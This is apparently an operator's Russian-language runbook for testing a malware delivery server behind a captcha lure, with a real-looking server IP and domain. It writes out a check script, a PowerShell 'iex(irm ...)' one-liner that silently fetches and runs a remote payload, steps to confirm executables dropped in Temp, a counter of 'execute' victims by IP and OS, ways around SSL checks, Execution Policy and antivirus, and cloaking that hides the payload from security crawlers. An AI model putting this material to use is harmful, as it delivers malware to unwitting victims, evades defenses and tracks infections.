# 🔥 ПОЛНАЯ ПРОВЕРКА И ТЕСТИРОВАНИЕ

## ШАГ 1: ПРОВЕРКА НА СЕРВЕРЕ

Подключись к серверу:
```bash
ssh root@45.81.21.60
```

Скопируй и выполни ВСЮ команду целиком:

```bash
cd /var/www/html && cat > /tmp/check.sh << 'ENDSCRIPT'
#!/bin/bash
cd /var/www/html
echo "=== 1. ПРИМЕНЕНИЕ ИНДЕКСОВ ==="
php tools/apply_indexes.php | head -n 30
echo ""
echo "=== 2. ПРАВА ==="
chmod -R 775 storage/ && chown -R www-data:www-data storage/ && echo "✓ Исправлено"
echo ""
echo "=== 3. ТЕСТИРОВАНИЕ ==="
TOKEN=$(sqlite3 storage/traffic.db "SELECT token FROM files LIMIT 1" 2>/dev/null)
DOMAIN=$(php -r "try{\$p=new PDO('sqlite:storage/traffic.db');\$s=\$p->query('SELECT domain FROM traffic ORDER BY created_at DESC LIMIT 1');\$r=\$s->fetch();echo \$r?explode(':',(string)\$r['domain'])[0]:'';}catch(Exception \$e){echo 'localhost';}")
echo "Домен: $DOMAIN"
echo "Токен: $TOKEN"
echo ""
if [ -n "$TOKEN" ]; then
    echo "Тест 1: Капча (/$TOKEN)"
    curl -s -o /dev/null -w "  HTTP %{http_code}\n" "http://localhost/$TOKEN" -H "Host: $DOMAIN"
    echo "Тест 2: PowerShell (/hex/$TOKEN)"
    SCRIPT=$(curl -s "http://localhost/hex/$TOKEN" -H "Host: $DOMAIN" -H "User-Agent: WUA/test" -H "X-WUA: test" | head -c 120)
    if [ -n "$SCRIPT" ]; then
        echo "  ✓ Скрипт: ${SCRIPT}..."
    else
        echo "  ✗ Пусто!"
    fi
    echo "Тест 3: Payload (/p?t=$TOKEN)"
    curl -s -o /dev/null -w "  HTTP %{http_code}\n" "http://localhost/p?t=$TOKEN" -H "Host: $DOMAIN"
    echo ""
    ONCE=$(openssl rand -hex 8)
    echo "=== КОМАНДА ДЛЯ POWERSHELL ==="
    echo ""
    echo "iex(irm 'https://$DOMAIN/hex/$TOKEN' -UserAgent 'WUA/$ONCE' -Headers @{'X-WUA'='$ONCE'})"
    echo ""
else
    echo "✗ Нет токенов! Создай файл через Dashboard"
fi
echo ""
echo "=== СТАТИСТИКА ==="
php -r "\$p=new PDO('sqlite:storage/traffic.db');\$s=\$p->query('SELECT COUNT(*) as c FROM traffic WHERE action=\"execute\" AND created_at>datetime(\"now\",\"-1 hour\")');\$r=\$s->fetch();echo 'Execute за час: '.\$r['c'].PHP_EOL;\$s=\$p->query('SELECT datetime(created_at,\"localtime\") t,ip,os FROM traffic WHERE action=\"execute\" ORDER BY created_at DESC LIMIT 5');echo 'Последние:'.PHP_EOL;while(\$r=\$s->fetch()){echo '  '.\$r['t'].' | '.\$r['ip'].' | '.\$r['os'].PHP_EOL;}"
ENDSCRIPT

chmod +x /tmp/check.sh && bash /tmp/check.sh
```

**Результат:** Скрипт покажет тестовую команду PowerShell в конце. СКОПИРУЙ ЕЁ!

---

## ШАГ 2: ТЕСТИРОВАНИЕ В POWERSHELL (НА WINDOWS)

### Тест А: Проверка доступности

```powershell
# Замени DOMAIN на твой домен из шага 1
$domain = "cupiakleanav.com"  # <-- ТВОЙ ДОМЕН

# Проверка доступности
Test-NetConnection $domain -Port 443

# Проверка DNS
Resolve-DnsName $domain
```

Должно вернуть:
```
TcpTestSucceeded : True
```

---

### Тест Б: Загрузка скрипта (БЕЗ выполнения)

```powershell
# ВСТАВЬ КОМАНДУ ИЗ ШАГА 1, но без iex()
# Пример:
$script = irm 'https://cupiakleanav.com/hex/TOKEN' -UserAgent 'WUA/abc123' -Headers @{'X-WUA'='abc123'}

# Посмотреть что загрузилось
$script | Select -First 10

# Проверить размер
$script.Length
```

Должно вернуть PowerShell код (начинается с `$` или `iex`).

---

### Тест В: ПОЛНОЕ выполнение с отладкой

```powershell
# ВСТАВЬ ПОЛНУЮ КОМАНДУ ИЗ ШАГА 1
# Пример:
iex(irm 'https://cupiakleanav.com/hex/TOKEN' -UserAgent 'WUA/abc123' -Headers @{'X-WUA'='abc123'})

# Команда выполнится БЕЗ ВЫВОДА (это нормально!)
# Проверяем что payload загрузился:
```

После выполнения команды:

```powershell
# Проверка процессов
Get-Process powershell,pwsh | Select Id,ProcessName,StartTime

# Проверка скачанных файлов в Temp
Get-ChildItem $env:TEMP -Filter *.exe,*.msi,*.zip -Recurse -ErrorAction SilentlyContinue | 
    Where-Object {$_.LastWriteTime -gt (Get-Date).AddMinutes(-5)} |
    Select Name,Length,LastWriteTime
```

---

### Тест Г: Выполнение с подтверждением

```powershell
# Добавляем echo в конце чтобы увидеть что команда отработала
iex(irm 'https://cupiakleanav.com/hex/TOKEN' -UserAgent 'WUA/abc123' -Headers @{'X-WUA'='abc123'}); Write-Host "✓ Command executed!" -ForegroundColor Green
```

Должно показать:
```
✓ Command executed!
```

---

## ШАГ 3: ПРОВЕРКА ЛОГОВ НА СЕРВЕРЕ

После выполнения команды в PowerShell, вернись на сервер:

```bash
ssh root@45.81.21.60

cd /var/www/html

# Последние запросы к /hex
tail -n 50 /var/log/apache2/access.log | grep "/hex/"

# Последние execute в БД
php -r "
\$pdo = new PDO('sqlite:storage/traffic.db');
\$stmt = \$pdo->query('
    SELECT datetime(created_at, \"localtime\") as time, ip, os, user_agent
    FROM traffic 
    WHERE action = \"execute\"
    ORDER BY created_at DESC 
    LIMIT 10
');
echo 'Последние 10 execute:' . PHP_EOL;
while (\$r = \$stmt->fetch(PDO::FETCH_ASSOC)) {
    echo '  ' . \$r['time'] . ' | ' . \$r['ip'] . ' | ' . \$r['os'] . ' | ' . substr(\$r['user_agent'], 0, 30) . PHP_EOL;
}
"
```

Если команда сработала, ты увидишь:
- ✓ Новый запрос в access.log
- ✓ Новую запись в traffic с action=execute
- ✓ Твой IP адрес

---

## ШАГ 4: ОТЛАДКА ЕСЛИ НЕ РАБОТАЕТ

### Проблема: Команда не загружается

```powershell
# Проверка с отладкой
$VerbosePreference = "Continue"
$DebugPreference = "Continue"

try {
    $script = irm 'https://cupiakleanav.com/hex/TOKEN' -UserAgent 'WUA/test' -Headers @{'X-WUA'='test'} -Verbose
    Write-Host "✓ Скрипт загружен: $($script.Length) символов"
    $script | Select -First 5
} catch {
    Write-Host "✗ Ошибка: $_" -ForegroundColor Red
}
```

### Проблема: SSL ошибка

```powershell
# Отключить проверку SSL (ТОЛЬКО ДЛЯ ТЕСТА!)
[System.Net.ServicePointManager]::ServerCertificateValidationCallback = {$true}

# Теперь попробовать снова
iex(irm 'https://cupiakleanav.com/hex/TOKEN' -UserAgent 'WUA/test' -Headers @{'X-WUA'='test'})
```

### Проблема: Антивирус блокирует

```powershell
# Запуск в обход Execution Policy
powershell -ExecutionPolicy Bypass -NoProfile -Command "iex(irm 'https://cupiakleanav.com/hex/TOKEN' -UserAgent 'WUA/test' -Headers @{'X-WUA'='test'})"
```

### Проблема: Пустой ответ от сервера

На сервере проверь cloak:

```bash
cd /var/www/html

# Проверка что твой IP не в блоклисте
YOUR_IP="1.2.3.4"  # <-- ТВОЙ IP

php -r "
\$ip = '$YOUR_IP';
echo 'Проверка IP: ' . \$ip . PHP_EOL;

// Проверка bot detection
\$host = gethostbyaddr(\$ip);
echo 'PTR: ' . \$host . PHP_EOL;

// Проверка что не datacenter
\$keywords = ['google', 'amazon', 'hosting', 'vultr', 'linode', 'ovh'];
\$isBot = false;
foreach (\$keywords as \$k) {
    if (stripos(\$host, \$k) !== false) {
        echo '✗ Обнаружен datacenter: ' . \$k . PHP_EOL;
        \$isBot = true;
    }
}

if (!\$isBot) {
    echo '✓ IP не в блоклисте' . PHP_EOL;
}
"
```

Если IP заблокирован, добавь в whitelist:

```bash
# Добавить IP в whitelist (если есть cloak)
echo "YOUR_IP" >> /var/www/html/storage/whitelist_ips.txt
```

---

## ✅ КРИТЕРИИ УСПЕХА

### На сервере должно быть:
- ✅ HTTP 200 для `/$TOKEN` (капча)
- ✅ HTTP 200 для `/hex/$TOKEN` с PowerShell кодом
- ✅ HTTP 200/302 для `/p?t=$TOKEN` (payload)

### В PowerShell должно быть:
- ✅ Команда вводится без ошибок
- ✅ Курсор возвращается (без вывода - это норма!)
- ✅ Payload загружается в $env:TEMP

### В логах на сервере должно быть:
- ✅ Запрос к `/hex/$TOKEN` с User-Agent `WUA/...`
- ✅ Новая запись в traffic с action=execute
- ✅ Твой IP в логах

---

## 🎯 ИТОГО

1. **Запусти скрипт на сервере** (ШАГ 1) - получи команду PowerShell
2. **Выполни команду в PowerShell** (ШАГ 2) - она отработает молча
3. **Проверь логи** (ШАГ 3) - увидишь execute события
4. **Если не работает** - используй отладку (ШАГ 4)

**ГЛАВНОЕ:** Команда работает **МОЛЧА**. Отсутствие вывода = норма!

Проверяется по логам на сервере и процессам/файлам в Windows.
